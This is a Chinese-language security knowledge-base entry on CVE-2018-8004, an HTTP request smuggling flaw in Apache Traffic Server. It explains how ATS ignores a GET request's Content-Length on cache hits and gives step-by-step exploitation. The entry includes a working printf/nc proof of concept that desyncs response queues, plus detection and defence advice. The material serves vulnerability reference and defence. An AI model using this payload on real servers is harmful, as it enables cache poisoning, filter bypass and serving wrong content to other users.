---
id: web-generic-http-smuggling-ats-cache-hit-ignores-content-length
title: Apache Traffic Server 缓存命中时忽略 GET 的 Content-Length（CVE-2018-8004）：请求体被当作后续请求，响应队列错位并可投毒
type: scenario
domain: web
path: web/generic/http-smuggling
technique: ats-cache-hit-content-length-ignored-desync
tags:
- web
- http-smuggling
- ats
- traffic-server
- cache-hit
- content-length
- request-splitting
- response-queue-desync
- cve
cve:
- CVE-2018-8004
affected_versions: Apache Traffic Server 6.0.0–6.2.2、7.0.0–7.1.3（原文通告标记；7.1.4/6.2.3 修复）
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1262
  verified_at: '2026-12-14T17:16:05+08:00'
  notes: 已对照原文核对：受影响版本 6.0.0–6.2.2、7.0.0–7.1.3（7.1.4/6.2.3 修复）与原文通告一致；PoC（预热 Content-Length:0 两次 → Content-Length:74 + 内嵌 GET /index.html?evil=cogip2000 + 受害者 /victim.html 收到 /index.html 响应、X-Location-echo 佐证）与原文一致。已修正失效 wikilink。未验证点：未在本环境复现；原文未演示完整受害者投毒链，confidence medium 合理。
url: /docs/web/generic/http-smuggling/web-generic-http-smuggling-ats-cache-hit-ignores-content-length/
draft: false
kb_aliases:
- ATS 缓存命中忽略 CL
- cache hit 请求体走私
- ATS 响应队列错位
- 合法语法 HTTP 拆分
- CVE-2018-8004
---

## 一句话结论

ATS 6.0.0–6.2.2、7.0.0–7.1.3 在**缓存命中**时不再读取 GET 请求的 `Content-Length`：攻击者发一个带 CL 与"body"（内含完整隐藏请求）的 GET，缓存未命中时行为正常，命中时 body 字节被当作新的请求转发给后端，ATS 因此多产生一个响应；前置代理按请求顺序把响应配对，受害者请求收到的就是隐藏请求的响应，形成请求/响应队列错位，且整个请求语法完全合法，能穿过 HaProxy 等严格代理。

## 原理

- **缓存状态影响解析**：ATS 在缓存 MISS 时按常规读取请求；在缓存 HIT 时跳过对 GET 的 Content-Length 处理（CVE-2018-8004 的 #3251"缓存命中时清空请求体"相关缺陷）。同一字节流在 HIT/MISS 下被解释成不同的请求边界。
- **隐藏请求藏在 body**：首查询 `GET /index.html?cache=zorg42` 带 `Content-Length: 71` 与一个完整的内嵌请求 `GET /index.html?cache=zorg43 ...`。MISS 时内嵌请求只是被忽略的 body；HIT 时它成为发往后端的新查询。
- **响应队列错位**：ATS 对一条前端请求返回两个响应（首查询 + 内嵌查询）。若前置代理（如 HaProxy）与 ATS 保持 keep-alive 并按顺序把响应配给请求，那么攻击者流水线中的第二条请求（如 `/victim.html`）会收到内嵌查询的响应，后续响应整体错位。
- **可穿过严格代理**：攻击查询没有任何非法 HTTP 语法（CL 合法、头名合法），因此不像 NULL/冒号空格类走私那样被 HaProxy 拦截；只要能命中 ATS 缓存即可生效。
- **危害**：请求被隐藏可绕过前端安全过滤；响应错位可让受害者拿到攻击者指定的页面/数据；结合缓存还可对其它用户投毒，并可与其它走私层叠加。

## 触发条件

- 受影响版本 ATS 作为缓存/代理，且与前置代理、后端均复用 keep-alive 连接；
- 目标 URL 可被缓存，攻击者能先预热缓存再在 HIT 状态下发送恶意流水线；
- 前置代理按顺序配对响应（HTTP/1.1 keep-alive 流水线常见）；
- 攻击者可发送原始字节并按序投递多条查询。

## 利用步骤

1. 预热缓存：经前置代理（原文 HaProxy 8001）发送 `GET /index.html?cache=<key>` + `Content-Length: 0`，重复两次确认已缓存（后端访问日志无新记录）。
2. 构造攻击流水线：第一条 `GET /index.html?cache=<key>` + `Content-Length: 74` + 空行 + body（一条完整的 `GET /index.html?evil=<key> HTTP/1.1` + Host + 空行）。
3. 紧跟受害者请求：`GET /victim.html?cache=<other> HTTP/1.1` + Host + 空行。
4. 发送后观察：`/victim.html` 返回的是 `/index.html` 的响应（`X-Location-echo: /index.html?evil=<key>`、`Age` 等头可佐证），说明响应队列已错位。
5. 把内嵌请求换成敏感路径或恶意内容，结合缓存投毒扩大影响；测试后清空缓存恢复。

## PoC

```bash
# 1) 预热缓存
printf 'GET /index.html?cache=cogip2000 HTTP/1.1\r\n'\
'Host: dummy-host7.example.com\r\n'\
'Cache-control: max-age=300\r\n'\
'Content-Length: 0\r\n'\
'\r\n'\
|nc -q 1 127.0.0.1 8001

# 2) 攻击：HIT 状态下 body 变成新请求，受害者请求收到错误响应
printf 'GET /index.html?cache=cogip2000 HTTP/1.1\r\n'\
'Host: dummy-host7.example.com\r\n'\
'Cache-control: max-age=300\r\n'\
'Content-Length: 74\r\n'\
'\r\n'\
'GET /index.html?evil=cogip2000 HTTP/1.1\r\n'\
'Host: dummy-host7.example.com\r\n'\
'\r\n'\
'GET /victim.html?cache=zorglub HTTP/1.1\r\n'\
'Host: dummy-host7.example.com\r\n'\
'\r\n'\
|nc -q 1 127.0.0.1 8001
```

```text
# 观察：/victim.html（本应 404）收到 /index.html 的响应
HTTP/1.1 200 OK
X-Location-echo: /index.html?evil=cogip2000
...
```

说明：原文在 ATS 7.1.1 + HaProxy + Nginx 环境实测得到上述错位响应；未演示完整受害者投毒链，confidence: medium。

## 变体与关联

- 变体：隐藏请求可换成任意方法/路径/头组合；预热与攻击可对同一缓存键循环执行，形成类似 DoS 的持续错位或精细缓存替换。
- 关联：[[web-generic-http-smuggling-cl0-backend-ignores-content-length]]（后端忽略 CL 的 CL.0；本卡是 ATS 自身在缓存命中时忽略 CL）、[[web-generic-http-smuggling-ats-header-name-space-cl-cache-poisoning]]、[[web-generic-http-smuggling-ats-huge-header-request-splitting]]（同 CVE 的另一触发面；NULL 字节截断 header 值属同类畸形行触发）。
- 关联：[[web-generic-http-smuggling-h2-request-tunnelling-access-control-bypass]]（请求隐藏/隧道绕过前端控制的同类目标）。
- 边界：缓存未命中、ATS 升级到修复版本（6.2.3+/7.1.4+）、前置代理不复用连接或按内容长度严格配对时失效。

## 检测与防御

- 检测：同一连接上 ATS 返回的响应数多于前端请求数；带 body 的 GET 且缓存命中；`X-Location-echo` 等回显路径与请求路径不一致；缓存中出现非预期响应内容。
- 防御：升级 ATS 到修复版本；无论缓存状态都一致地消费/忽略 GET 的 body；对带 body 的 GET 直接拒绝；禁用前后端连接复用或在缓存命中时强制 `Connection: close`；前置代理按请求 ID/内容校验响应配对。
